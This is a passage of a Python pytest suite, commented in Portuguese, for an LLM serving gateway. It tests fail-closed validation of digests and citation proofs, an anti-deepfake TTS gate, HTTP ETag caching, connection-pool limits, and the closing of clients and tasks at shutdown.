            messages=[],
            evidence=[],
            claims=[],
            quantization=None,
            max_context_tokens=4096,
            max_tokens=512,
            temperature=non_finite,
            timeout_seconds=30.0,
            buffer_until_verified=False,
        )
        bad_job = AsyncInferenceJobRequest.model_construct(
            request=bad_stream_req,
            queue_name="arkhe.serving.inference",
            priority=5,
            idempotency_key=None,
        )
        with pytest.raises(ValueError):
            _compute_job_payload_sha256(bad_job)

    # 2) TTS G0 (_candidate_digest): equivalência NFC/NFD e rejeição fail-closed de NaN/Infinity.
    g0_nfc = TtsAntiDeepfakeGate._candidate_digest(
        voice=f"voz-{nfc_text}",
        language="pt-BR",
        consent_scope=f"escopo-{nfc_text}",
        tenant_id=f"tenant-{nfc_text}",
        turn_id=f"turn-{nfc_text}",
    )
    g0_nfd = TtsAntiDeepfakeGate._candidate_digest(
        voice=f"voz-{nfd_text}",
        language="pt-BR",
        consent_scope=f"escopo-{nfd_text}",
        tenant_id=f"tenant-{nfd_text}",
        turn_id=f"turn-{nfd_text}",
    )
    assert len(g0_nfc) == 64
    assert g0_nfc == g0_nfd

    # 3) TTS C2PA (tag_synthetic_audio): equivalência NFC/NFD e rejeição fail-closed de NaN/Infinity.
    policy = TtsVoicePolicy(
        allowed_tts_voices=(f"voz-{nfc_text}", f"voz-{nfd_text}"),
        allowed_consent_scopes=(f"escopo-{nfc_text}", f"escopo-{nfd_text}"),
    )
    gov = TtsAntiDeepfakeGate(policy)
    receipt = gov.evaluate_candidate_act(
        voice=f"voz-{nfc_text}",
        language="pt-BR",
        consent_scope=f"escopo-{nfc_text}",
        tenant_id="tenant-tts",
        turn_id="turn-tts-1",
    )
    tag_nfc = TtsAntiDeepfakeGate.tag_synthetic_audio(
        audio_bytes=b"pcm-audio-frame",
        voice=f"voz-{nfc_text}",
        consent_scope=f"escopo-{nfc_text}",
        receipt_header=receipt,
    )
    tag_nfd = TtsAntiDeepfakeGate.tag_synthetic_audio(
        audio_bytes=b"pcm-audio-frame",
        voice=f"voz-{nfd_text}",
        consent_scope=f"escopo-{nfd_text}",
        receipt_header=receipt,
    )
    assert len(tag_nfc.c2pa_manifest_digest) == 64
    assert tag_nfc.c2pa_manifest_digest == tag_nfd.c2pa_manifest_digest

    bad_receipt = ReceiptEpochHeader.model_construct(
        receipt_id=receipt.receipt_id,
        policy_epoch=float("nan"),  # type: ignore[arg-type]
        safety_plane_epoch=receipt.safety_plane_epoch,
        gate_signatures=receipt.gate_signatures,
        g3_independent_signature=receipt.g3_independent_signature,
        h5_fs_state=receipt.h5_fs_state,
        h4_dual_tee_attestation=receipt.h4_dual_tee_attestation,
        v0_formal_anchor_digest=receipt.v0_formal_anchor_digest,
        containment_level=receipt.containment_level,
        receipt_digest=receipt.receipt_digest,
    )
    with pytest.raises(ValueError):
        TtsAntiDeepfakeGate.tag_synthetic_audio(
            audio_bytes=b"pcm-audio-frame",
            voice=f"voz-{nfc_text}",
            consent_scope=f"escopo-{nfc_text}",
            receipt_header=bad_receipt,
        )

    for non_finite in (float("nan"), float("inf"), float("-inf")):
        with pytest.raises(ValueError):
            _jcs_canonical_bytes({"stage": "G0", "metric": non_finite})
        with pytest.raises(ValueError):
            _jcs_canonical_bytes({"ring_stage": "C4", "metric": non_finite})


def test_ask_citation_verifier_rejects_unknown_proof_keys() -> None:
    """Rejeita fail-closed chaves desconhecidas ou placeholders em citation_proof de arkhe-ask."""

    async def _run() -> None:
        mock_unknown_key_ask = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(
                    200,
                    json={
                        "citation_proof": {
                            "tenant_id": "tenant-strict",
                            "evidence_ids": ["ev-1"],
                            "record_digest": "a" * 64,
                            "placeholder_extra_key": "injected",
                        }
                    },
                )
            )
        )
        verifier = ArkheAskCitationVerifier(
            "http://arkhe-ask.local",
            client=mock_unknown_key_ask,
        )
        with pytest.raises(UpstreamServingError) as exc_info:
            await verifier.verify(
                tenant_id="tenant-strict",
                query="Qual protocolo?",
                answer="Resposta suportada",
                evidence=[
                    EvidenceChunk(
                        id="ev-1",
                        text="Resposta suportada",
                        tenant_id="tenant-strict",
                    )
                ],
                claims=[],
            )
        assert exc_info.value.error_code == "unknown_citation_proof_fields"
        await mock_unknown_key_ask.aclose()

    asyncio.run(_run())


def test_serving_gateway_rejects_all_zero_algorithm_card_digest_placeholder() -> None:
    """Teste consumidor fail-closed: rejeita digest placeholder zerado ('0'*64) sem promover para CALIBRATED_UNDER_SHIFT."""
    zero_digest = "0" * 64
    prefixed_zero_digest = f"0x{zero_digest}"
    evidence_payload = [
        {
            "id": "ev-zero-1",
            "text": "Recibos AFiR utilizam assinatura ML-DSA-65 e hash BLAKE3 com verificação fail-closed.",
            "tenant_id": "tenant-zero",
        }
    ]
    supported_answer = "Recibos AFiR utilizam assinatura ML-DSA-65 e hash BLAKE3."

    # 1) CitationProofContract rejeita algorithm_card_digest zerado (com ou sem prefixo 0x).
    for candidate in (zero_digest, prefixed_zero_digest):
        with pytest.raises(ValueError, match="não pode ser digest placeholder zerado"):
            CitationProofContract(
                tenant_id="tenant-zero",
                evidence_ids=["ev-zero-1"],
                record_digest="d" * 64,
                verifier_backend=CitationGateMode.ARKHE_ASK,
                algorithm_card_digest=candidate,
                derived_epistemic_state="CALIBRATED_UNDER_SHIFT",
            )

    # 2) derive_serving_epistemic_state nunca promove digest zerado para CALIBRATED_UNDER_SHIFT.
    for candidate in (zero_digest, prefixed_zero_digest, f"  0X{zero_digest}  "):
        with pytest.raises(ValueError, match="não pode ser digest placeholder zerado"):
            derive_serving_epistemic_state(
                verified=True,
                record_digest="d" * 64,
                evidence_ids=["ev-zero-1"],
                algorithm_card_digest=candidate,
            )

    # 3) GatewayConfig rejeita algorithm_card_digest zerado na inicialização.
    with pytest.raises(ValueError, match="não pode ser digest placeholder zerado"):
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            allow_insecure_unauthenticated=True,
            algorithm_card_digest=zero_digest,
        )

    async def _run() -> None:
        # 4) ArkheAskCitationVerifier.verify rejeita fail-closed resposta upstream com algorithm_card_digest zerado.
        for candidate in (zero_digest, prefixed_zero_digest):
            mock_zero_ask = httpx.AsyncClient(
                transport=httpx.MockTransport(
                    lambda _req, digest=candidate: httpx.Response(
                        200,
                        json={
                            "citation_proof": {
                                "tenant_id": "tenant-zero",
                                "evidence_ids": ["ev-zero-1"],
                                "record_digest": "e" * 64,
                                "algorithm_card_digest": digest,
                            }
                        },
                    )
                )
            )
            ask_verifier = ArkheAskCitationVerifier(
                "http://arkhe-ask.local",
                client=mock_zero_ask,
            )
            with pytest.raises(UpstreamServingError) as exc_info:
                await ask_verifier.verify(
                    tenant_id="tenant-zero",
                    query="Qual assinatura?",
                    answer=supported_answer,
                    evidence=[
                        EvidenceChunk(
                            id="ev-zero-1",
                            text=evidence_payload[0]["text"],
                            tenant_id="tenant-zero",
                        )
                    ],
                    claims=[],
                )
            assert exc_info.value.error_code == "invalid_verifier_response"
            await mock_zero_ask.aclose()

        # 5) Fluxo HTTP end-to-end /v1/serving/stream falha fechado (503) sem emitir CALIBRATED_UNDER_SHIFT.
        def handler(request: httpx.Request) -> httpx.Response:
            if request.url.path == "/v1/chat/completions":
                return httpx.Response(
                    200,
                    content=_vllm_sse_bytes([supported_answer]),
                    headers={"content-type": "text/event-stream"},
                )
            if request.url.path == "/v1/ask":
                return httpx.Response(
                    200,
                    json={
                        "citation_proof": {
                            "tenant_id": "tenant-zero",
                            "evidence_ids": ["ev-zero-1"],
                            "record_digest": "f" * 64,
                            "algorithm_card_digest": zero_digest,
                        }
                    },
                )
            return httpx.Response(404)

        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                arkhe_ask_url="http://arkhe-ask.local",
                citation_gate_mode=CitationGateMode.ARKHE_ASK,
                allow_insecure_unauthenticated=True,
            ),
            upstream_client=mock_client,
            verifier=ArkheAskCitationVerifier("http://arkhe-ask.local", client=mock_client),
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://gateway.test"
        ) as client:
            resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-zero",
                    "model": "qwen2.5",
                    "prompt": "Qual assinatura os recibos AFiR utilizam?",
                    "evidence": evidence_payload,
                    "buffer_until_verified": True,
                },
            )
            assert resp.status_code == 503
            body = resp.json()
            assert body["fail_closed"] is True
            assert body["error"] == "invalid_verifier_response"
            assert "CALIBRATED_UNDER_SHIFT" not in resp.text

        await mock_client.aclose()

    asyncio.run(_run())


def test_serving_gateway_http_caching_etag_304_and_cache_control() -> None:
    """Teste consumidor: caching HTTP condicional (ETag forte, If-None-Match -> 304, Cache-Control, Vary)."""

    async def _run() -> None:
        mock_client = httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda _req: httpx.Response(200, content=_vllm_sse_bytes(["Resposta ok."]))
            )
        )
        queue = InMemoryJobQueue()
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                api_bearer_token="secret-http-cache-token",
                rate_limit_requests=30,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=queue,
            run_background_worker=False,
        )

        auth_headers = {
            "Authorization": "Bearer secret-http-cache-token",
            "X-Tenant-Id": "tenant-cache",
        }
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://gateway.test"
        ) as client:
            # 1) /healthz e /metrics emitem Cache-Control: no-store.
            health_resp = await client.get("/healthz")
            assert health_resp.status_code == 200
            assert health_resp.headers.get("cache-control") == "no-store"

            metrics_resp = await client.get("/metrics")
            assert metrics_resp.status_code == 200
            assert metrics_resp.headers.get("cache-control") == "no-store"

            # 2) Enfileira job (estado inicial: queued) e consulta status.
            enqueue_resp = await client.post(
                "/v1/serving/jobs",
                headers={"Authorization": "Bearer secret-http-cache-token"},
                json={
                    "request": {
                        "tenant_id": "tenant-cache",
                        "model": "qwen2.5",
                        "prompt": "Resumo do cache HTTP",
                    }
                },
            )
            assert enqueue_resp.status_code == 202
            job_id = enqueue_resp.json()["job_id"]

            resp_200 = await client.get(f"/v1/serving/jobs/{job_id}", headers=auth_headers)
            assert resp_200.status_code == 200
            etag_queued = resp_200.headers.get("etag")
            assert etag_queued is not None
            assert etag_queued.startswith('"') and etag_queued.endswith('"')
            assert len(etag_queued) == 66  # "<64 hex chars>"

            expected_canonical = json.dumps(
                resp_200.json(),
                sort_keys=True,
                separators=(",", ":"),
                ensure_ascii=False,
            ).encode("utf-8")
            expected_etag = f'"{hashlib.sha256(expected_canonical).hexdigest()}"'
            assert etag_queued == expected_etag
            assert resp_200.headers.get("cache-control") == "private, no-cache"
            assert resp_200.headers.get("vary") == "Authorization, X-Tenant-Id"

            # 3) If-None-Match exato -> 304 Not Modified com corpo vazio e cabeçalhos preservados.
            resp_304 = await client.get(
                f"/v1/serving/jobs/{job_id}",
                headers={**auth_headers, "If-None-Match": etag_queued},
            )
            assert resp_304.status_code == 304
            assert resp_304.content == b""
            assert resp_304.headers.get("etag") == etag_queued
            assert resp_304.headers.get("cache-control") == "private, no-cache"
            assert resp_304.headers.get("vary") == "Authorization, X-Tenant-Id"

            # 4) If-None-Match com formato fraco W/<etag> (RFC 9110 §13.1.2) -> 304 Not Modified.
            resp_304_weak = await client.get(
                f"/v1/serving/jobs/{job_id}",
                headers={**auth_headers, "If-None-Match": f"W/{etag_queued}"},
            )
            assert resp_304_weak.status_code == 304
            assert resp_304_weak.content == b""
            assert resp_304_weak.headers.get("etag") == etag_queued
            assert resp_304_weak.headers.get("cache-control") == "private, no-cache"
            assert resp_304_weak.headers.get("vary") == "Authorization, X-Tenant-Id"

            # 5) If-None-Match com lista de ETags contendo match fraco -> 304 Not Modified.
            resp_304_list = await client.get(
                f"/v1/serving/jobs/{job_id}",
                headers={
                    **auth_headers,
                    "If-None-Match": f'"{"0" * 64}", W/{etag_queued}',
                },
            )
            assert resp_304_list.status_code == 304
            assert resp_304_list.content == b""

            # 6) If-None-Match divergente -> 200 OK com mesmo ETag atual.
            resp_mismatch = await client.get(
                f"/v1/serving/jobs/{job_id}",
                headers={**auth_headers, "If-None-Match": f'"{"f" * 64}"'},
            )
            assert resp_mismatch.status_code == 200
            assert resp_mismatch.headers.get("etag") == etag_queued
            assert resp_mismatch.json()["job_id"] == job_id

            # 7) Mudança de estado para terminal (completed) gera novo ETag e Cache-Control imutável.
            record = await queue.get(job_id)
            assert record is not None
            await queue.update(
                record.model_copy(
                    update={
                        "status": JobStatus.COMPLETED,
                        "answer": "Resposta final concluída.",
                    }
                )
            )
            resp_completed = await client.get(
                f"/v1/serving/jobs/{job_id}",
                headers={**auth_headers, "If-None-Match": etag_queued},
            )
            assert resp_completed.status_code == 200
            etag_completed = resp_completed.headers.get("etag")
            assert etag_completed is not None
            assert etag_completed != etag_queued
            assert resp_completed.headers.get("cache-control") == "private, max-age=60, immutable"
            assert resp_completed.headers.get("vary") == "Authorization, X-Tenant-Id"

            # 8) Revalidação com o novo ETag em estado terminal -> 304 Not Modified com cache imutável.
            resp_completed_304 = await client.get(
                f"/v1/serving/jobs/{job_id}",
                headers={**auth_headers, "If-None-Match": etag_completed},
            )
            assert resp_completed_304.status_code == 304
            assert resp_completed_304.content == b""
            assert resp_completed_304.headers.get("etag") == etag_completed
            assert (
                resp_completed_304.headers.get("cache-control") == "private, max-age=60, immutable"
            )
            assert resp_completed_304.headers.get("vary") == "Authorization, X-Tenant-Id"

            # 9) Estado terminal failed também usa Cache-Control imutável e invalida ETag anterior.
            record_after = await queue.get(job_id)
            assert record_after is not None
            await queue.update(
                record_after.model_copy(
                    update={
                        "status": JobStatus.FAILED,
                        "error_code": "worker_error",
                        "detail": "Falha simulada",
                    }
                )
            )
            resp_failed = await client.get(
                f"/v1/serving/jobs/{job_id}",
                headers={**auth_headers, "If-None-Match": etag_completed},
            )
            assert resp_failed.status_code == 200
            etag_failed = resp_failed.headers.get("etag")
            assert etag_failed is not None
            assert etag_failed != etag_completed
            assert resp_failed.headers.get("cache-control") == "private, max-age=60, immutable"
            assert resp_failed.headers.get("vary") == "Authorization, X-Tenant-Id"

        await mock_client.aclose()

    asyncio.run(_run())


def test_async_closable_protocol_and_gateway_config_pool_limits() -> None:
    """Valida o contrato `AsyncClosableProtocol` e limites fail-closed de pool HTTP em `GatewayConfig`."""

    class _ClosableResource:
        def __init__(self) -> None:
            self.closed = False

        async def aclose(self) -> None:
            self.closed = True

    class _NonClosableResource:
        pass

    resource = _ClosableResource()
    assert isinstance(resource, AsyncClosableProtocol)
    assert not isinstance(_NonClosableResource(), AsyncClosableProtocol)
    asyncio.run(resource.aclose())
    assert resource.closed is True

    cfg = GatewayConfig(
        allow_insecure_unauthenticated=True,
        upstream_max_connections=64,
        upstream_max_keepalive_connections=16,
        upstream_keepalive_expiry_seconds=45.0,
    )
    limits = cfg.to_httpx_limits()
    assert limits.max_connections == 64
    assert limits.max_keepalive_connections == 16
    assert limits.keepalive_expiry == 45.0

    with pytest.raises(ValueError, match="upstream_max_connections"):
        GatewayConfig(allow_insecure_unauthenticated=True, upstream_max_connections=0)
    with pytest.raises(ValueError, match="upstream_max_keepalive_connections"):
        GatewayConfig(
            allow_insecure_unauthenticated=True,
            upstream_max_connections=8,
            upstream_max_keepalive_connections=16,
        )
    with pytest.raises(ValueError, match="upstream_keepalive_expiry_seconds"):
        GatewayConfig(
            allow_insecure_unauthenticated=True,
            upstream_keepalive_expiry_seconds=0.0,
        )
    with pytest.raises(ValueError, match="upstream_keepalive_expiry_seconds"):
        GatewayConfig(
            allow_insecure_unauthenticated=True,
            upstream_keepalive_expiry_seconds=float("nan"),
        )


def test_upstream_proxy_and_citation_verifier_reuse_lazy_httpx_client_and_close(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Teste consumidor: reuso de httpx.AsyncClient lazy + httpx.Limits + aclose/__aexit__."""
    created_clients: list[Any] = []
    real_async_client = httpx.AsyncClient

    def _handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/chat/completions":
            body = json.loads(request.content.decode("utf-8"))
            if body.get("stream") is False:
                return httpx.Response(
                    200,
                    json={
                        "choices": [
                            {
                                "message": {
                                    "content": json.dumps(
                                        {
                                            "regions": [
                                                {
                                                    "text": "ML-DSA-65",
                                                    "bbox": [0.1, 0.1, 0.4, 0.3],
                                                    "confidence": 0.99,
                                                }
                                            ]
                                        }
                                    )
                                }
                            }
                        ]
                    },
                )
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(["Usa ", "ML-DSA-65."]),
                headers={"content-type": "text/event-stream"},
            )
        if request.url.path == "/v1/ask":
            return httpx.Response(
                200,
                json={
                    "citation_proof": {
                        "tenant_id": "tenant-pool",
                        "evidence_ids": ["ev-1"],
                        "record_digest": "ab" * 32,
                    }
                },
            )
        return httpx.Response(404)

    class _TrackingAsyncClient(real_async_client):  # type: ignore[misc]
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            self.recorded_limits = kwargs.get("limits")
            self.aclose_calls = 0
            kwargs.setdefault("transport", httpx.MockTransport(_handler))
            super().__init__(*args, **kwargs)
            created_clients.append(self)

        async def aclose(self) -> None:
            self.aclose_calls += 1
            await super().aclose()

    monkeypatch.setattr(httpx, "AsyncClient", _TrackingAsyncClient)

    async def _run() -> None:
        custom_limits = httpx.Limits(
            max_connections=42,
            max_keepalive_connections=12,
            keepalive_expiry=15.0,
        )
        req = ServingStreamRequest(
            tenant_id="tenant-pool",
            model="qwen2.5-7b-instruct",
            backend=ServingBackend.VLLM,
            prompt="Qual algoritmo?",
        )
        vision_req = VisionExtractRequest(
            tenant_id="tenant-pool",
            model="qwen2.5-vl",
            backend=ServingBackend.VLLM,
            mime_type="image/png",
            image_base64=base64.b64encode(b"fake-image-bytes").decode("ascii"),
            prompt="Extrair texto",
        )

        # 1) UpstreamInferenceProxy reutiliza o mesmo cliente entre open_token_stream e extract_vision.
        async with UpstreamInferenceProxy(
            vllm_base_url="http://vllm.local",
            ollama_base_url="http://ollama.local",
            limits=custom_limits,
        ) as proxy:
            assert isinstance(proxy, AsyncClosableProtocol)
            assert len(created_clients) == 0  # Lazy: nenhum cliente antes da 1a chamada.

            async with proxy.open_token_stream(req) as stream_1:
                tokens_1 = [tok async for tok in stream_1]
            assert "".join(tokens_1) == "Usa ML-DSA-65."
            assert len(created_clients) == 1
            proxy_client = created_clients[0]
            assert proxy_client.recorded_limits == custom_limits
            assert proxy_client.aclose_calls == 0

            async with proxy.open_token_stream(req) as stream_2:
                tokens_2 = [tok async for tok in stream_2]
            assert "".join(tokens_2) == "Usa ML-DSA-65."

            extracted_text, regions = await proxy.extract_vision(
                vision_req,
                image_base64=vision_req.image_base64,
                image_sha256="1" * 64,
            )
            assert extracted_text == "ML-DSA-65"
            assert len(regions) == 1
            assert len(created_clients) == 1  # Reutilizou o mesmo cliente nas 3 chamadas.
            assert proxy_client.aclose_calls == 0

        assert proxy_client.aclose_calls == 1
        assert proxy_client.is_closed is True

        # 2) ArkheAskCitationVerifier reutiliza o mesmo cliente em múltiplas chamadas e fecha no __aexit__.
        evidence = [EvidenceChunk(id="ev-1", text="O protocolo usa ML-DSA-65.")]
        async with ArkheAskCitationVerifier(
            "http://arkhe-ask.local",
            limits=custom_limits,
        ) as verifier:
            assert isinstance(verifier, AsyncClosableProtocol)
            assert len(created_clients) == 1

            r1 = await verifier.verify(
                tenant_id="tenant-pool",
                query="Qual algoritmo?",
                answer="Usa ML-DSA-65.",
                evidence=evidence,
                claims=[],
            )
            r2 = await verifier.verify(
                tenant_id="tenant-pool",
                query="Qual algoritmo?",
                answer="Usa ML-DSA-65.",
                evidence=evidence,
                claims=[],
            )
            assert r1.verified is True and r2.verified is True
            assert len(created_clients) == 2
            verifier_client = created_clients[1]
            assert verifier_client.recorded_limits == custom_limits
            assert verifier_client.aclose_calls == 0

        assert verifier_client.aclose_calls == 1
        assert verifier_client.is_closed is True

        # 3) Cliente injetado externamente NÃO deve ser fechado pelo aclose() do proxy/verifier.
        external_client = real_async_client(transport=httpx.MockTransport(_handler))
        async with UpstreamInferenceProxy(
            vllm_base_url="http://vllm.local",
            ollama_base_url="http://ollama.local",
            client=external_client,
        ) as injected_proxy:
            async with injected_proxy.open_token_stream(req) as stream_3:
                _ = [tok async for tok in stream_3]
        assert external_client.is_closed is False
        await external_client.aclose()

    asyncio.run(_run())


def test_stt_tts_and_redis_queue_async_context_manager_reuse_and_aclose(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Valida reuso lazy e fechamento via __aexit__/aclose em STT, TTS e RedisJobQueue."""
    created_clients: list[Any] = []
    real_async_client = httpx.AsyncClient

    def _handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/audio/transcriptions":
            return httpx.Response(200, json={"text": "olá"})
        if request.url.path == "/v1/audio/speech":
            return httpx.Response(200, content=b"\x01\x02\x03\x04")
        return httpx.Response(404)

    class _TrackingAsyncClient(real_async_client):  # type: ignore[misc]
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            self.aclose_calls = 0
            kwargs.setdefault("transport", httpx.MockTransport(_handler))
            super().__init__(*args, **kwargs)
            created_clients.append(self)

        async def aclose(self) -> None:
            self.aclose_calls += 1
            await super().aclose()

    class _FakeLazyRedis:
        def __init__(self) -> None:
            self.closed = False

        async def ping(self) -> bool:
            return True

        async def aclose(self) -> None:
            self.closed = True

    created_redis: list[_FakeLazyRedis] = []

    class _FakeRedisAsyncioModule:
        @staticmethod
        def from_url(_url: str, *, decode_responses: bool = True) -> _FakeLazyRedis:
            assert decode_responses is True
            inst = _FakeLazyRedis()
            created_redis.append(inst)
            return inst

    import importlib as _importlib

    real_import_module = _importlib.import_module

    def _patched_import(name: str, package: str | None = None) -> Any:
        if name == "redis.asyncio":
            return _FakeRedisAsyncioModule
        return real_import_module(name, package)

    monkeypatch.setattr(httpx, "AsyncClient", _TrackingAsyncClient)
    monkeypatch.setattr(_importlib, "import_module", _patched_import)

    async def _audio_gen() -> AsyncIterator[bytes]:
        yield b"pcm-chunk"

    async def _text_gen() -> AsyncIterator[str]:
        yield "Olá mundo"

    async def _run() -> None:
        async with WhisperStreamingSttAdapter(base_url="http://whisper.local") as stt:
            assert isinstance(stt, AsyncClosableProtocol)
            chunks_1 = [
                c
                async for c in stt.stream_transcribe(
                    _audio_gen(),
                    mime_type="audio/pcm",
                    language="pt-BR",
                    sample_rate_hz=16000,
                )
            ]
            chunks_2 = [
                c
                async for c in stt.stream_transcribe(
                    _audio_gen(),
                    mime_type="audio/pcm",
                    language="pt-BR",
                    sample_rate_hz=16000,
                )
            ]
            assert chunks_1[0].text == "olá" and chunks_2[0].text == "olá"
            assert len(created_clients) == 1
        assert created_clients[0].aclose_calls == 1
        assert created_clients[0].is_closed is True

        async with PiperStreamingTtsAdapter(base_url="http://piper.local") as tts:
            assert isinstance(tts, AsyncClosableProtocol)
            tts_1 = [
                c
                async for c in tts.stream_synthesize(
                    _text_gen(),
                    voice="pt_BR-faber-medium",
                    language="pt-BR",
                )
            ]
            tts_2 = [
                c
                async for c in tts.stream_synthesize(
                    _text_gen(),
                    voice="pt_BR-faber-medium",
                    language="pt-BR",
                )
            ]
            assert len(tts_1) == 1 and len(tts_2) == 1
            assert len(created_clients) == 2
        assert created_clients[1].aclose_calls == 1
        assert created_clients[1].is_closed is True

        async with RedisJobQueue("redis://127.0.0.1:6379/0") as redis_queue:
            assert isinstance(redis_queue, AsyncClosableProtocol)
            pong = await redis_queue.ping()
            assert pong == {"backend": "redis", "ready": True}
            assert len(created_redis) == 1
            assert created_redis[0].closed is False
        assert created_redis[0].closed is True

        # Redis associado à fila também é encerrado ordenadamente no __aexit__/aclose.
        external_redis = _FakeLazyRedis()
        async with RedisJobQueue(
            "redis://127.0.0.1:6379/0",
            redis_client=external_redis,
        ) as injected_queue:
            assert (await injected_queue.ping())["ready"] is True
        assert external_redis.closed is True

    asyncio.run(_run())


def test_serving_gateway_lifespan_closes_resources_drains_tasks_and_cleans_started_job_ids(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Teste consumidor: lifespan fecha clientes HTTP/Redis, drena tasks e limpa started_job_ids."""
    created_http_clients: list[Any] = []
    real_async_client = httpx.AsyncClient

    def _handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/chat/completions":
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(["Usa ML-DSA-65."]),
                headers={"content-type": "text/event-stream"},
            )
        if request.url.path == "/v1/ask":
            return httpx.Response(
                200,
                json={
                    "citation_proof": {
                        "tenant_id": "tenant-life",
                        "evidence_ids": ["ev-1"],
                        "record_digest": "cd" * 32,
                    }
                },
            )
        if request.url.path == "/v1/audio/transcriptions":
            return httpx.Response(200, json={"text": "ok"})
        if request.url.path == "/v1/audio/speech":
            return httpx.Response(200, content=b"\x01\x02")
        return httpx.Response(404)

    class _TrackingAsyncClient(real_async_client):  # type: ignore[misc]
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            self.aclose_calls = 0
            kwargs.setdefault("transport", httpx.MockTransport(_handler))
            super().__init__(*args, **kwargs)
            created_http_clients.append(self)

        async def aclose(self) -> None:
            self.aclose_calls += 1
            await super().aclose()

    class _FakeLazyRedis:
        def __init__(self) -> None:
            self.closed = False

        async def ping(self) -> bool:
            return True

        async def aclose(self) -> None:
            self.closed = True

    created_redis: list[_FakeLazyRedis] = []

    class _FakeRedisAsyncioModule:
        @staticmethod
        def from_url(_url: str, *, decode_responses: bool = True) -> _FakeLazyRedis:
            inst = _FakeLazyRedis()
            created_redis.append(inst)
            return inst

    import importlib as _importlib

    real_import_module = _importlib.import_module

    def _patched_import(name: str, package: str | None = None) -> Any:
        if name == "redis.asyncio":
            return _FakeRedisAsyncioModule
        return real_import_module(name, package)

    monkeypatch.setattr(httpx, "AsyncClient", _TrackingAsyncClient)
    monkeypatch.setattr(_importlib, "import_module", _patched_import)

    async def _run_lifespan_shutdown() -> None:
        cfg = GatewayConfig(
            vllm_base_url="http://vllm.local",
            arkhe_ask_url="http://arkhe-ask.local",
            whisper_base_url="http://whisper.local",
            piper_base_url="http://piper.local",
            redis_url="redis://127.0.0.1:6379/0",
            citation_gate_mode=CitationGateMode.ARKHE_ASK,
            allow_insecure_unauthenticated=True,
        )
        app = create_serving_gateway_app(cfg)

        async def _audio_gen() -> AsyncIterator[bytes]:
            yield b"pcm"

        async def _text_gen() -> AsyncIterator[str]:
            yield "Olá"

        async def _never_finishes() -> None:
            await asyncio.sleep(3600)

        async with app.router.lifespan_context(app):
            req = ServingStreamRequest(
                tenant_id="tenant-life",
                model="qwen2.5",
                backend=ServingBackend.VLLM,
                prompt="Teste lifespan",
            )
            async with app.state.upstream_proxy.open_token_stream(req) as stream:
                _ = [tok async for tok in stream]
            await app.state.citation_verifier.verify(
                tenant_id="tenant-life",
                query="q",
                answer="Usa ML-DSA-65.",
                evidence=[EvidenceChunk(id="ev-1", text="Usa ML-DSA-65.")],
                claims=[],
            )
            _ = [
                c
                async for c in app.state.stt_adapter.stream_transcribe(
                    _audio_gen(),
                    mime_type="audio/pcm",
                    language="pt-BR",
                    sample_rate_hz=16000,
                )
            ]
            _ = [
                c
                async for c in app.state.tts_adapter.stream_synthesize(
                    _text_gen(),
                    voice="pt_BR-faber-medium",
                    language="pt-BR",
                )
            ]
            await app.state.job_queue.ping()

            pending_task = asyncio.create_task(_never_finishes())
            app.state.background_tasks.add(pending_task)
            app.state.started_job_ids.add("job-stale-pending")
            assert len(created_http_clients) == 1
            assert app.state.shared_upstream_client is created_http_clients[0]
            assert len(created_redis) == 1
            assert all(not c.is_closed for c in created_http_clients)
            assert created_redis[0].closed is False

        # Ao sair do lifespan, todos os clientes HTTP/Redis, tasks e started_job_ids são limpos.
        assert all(c.is_closed and c.aclose_calls == 1 for c in created_http_clients)
        assert created_redis[0].closed is True
        assert pending_task.cancelled() is True
        assert len(app.state.background_tasks) == 0
        assert len(app.state.started_job_ids) == 0

    asyncio.run(_run_lifespan_shutdown())

    # Valida também limpeza automática de started_job_ids ao concluir job em InMemoryJobQueue.
    monkeypatch.setattr(httpx, "AsyncClient", real_async_client)

    async def _run_job_cleanup() -> None:
        upstream_calls = 0

        def _counting_handler(request: httpx.Request) -> httpx.Response:
            nonlocal upstream_calls
            if request.url.path == "/v1/chat/completions":
                upstream_calls += 1
                return httpx.Response(
                    200,
                    content=_vllm_sse_bytes(["O protocolo usa ML-DSA-65."]),
                    headers={"content-type": "text/event-stream"},
                )
            return httpx.Response(404)

        mock_client = real_async_client(transport=httpx.MockTransport(_counting_handler))
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                allow_insecure_unauthenticated=True,
                rate_limit_requests=100,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            run_background_worker=True,
        )
        payload = {
            "queue_name": "arkhe.serving.cleanup",
            "idempotency_key": "idem-cleanup-1",
            "request": {
                "tenant_id": "tenant-clean",
                "model": "qwen2.5",
                "backend": "vllm",
                "prompt": "Qual assinatura?",
                "evidence": [{"id": "ev-1", "text": "O protocolo usa ML-DSA-65."}],
            },
        }
        async with app.router.lifespan_context(app):
            async with real_async_client(
                transport=httpx.ASGITransport(app=app),
                base_url="http://gateway.test",
            ) as client:
                enqueue_resp = await client.post("/v1/serving/jobs", json=payload)
                assert enqueue_resp.status_code == 202
                job_id = enqueue_resp.json()["job_id"]

                for _ in range(50):
                    poll = await client.get(
                        f"/v1/serving/jobs/{job_id}",
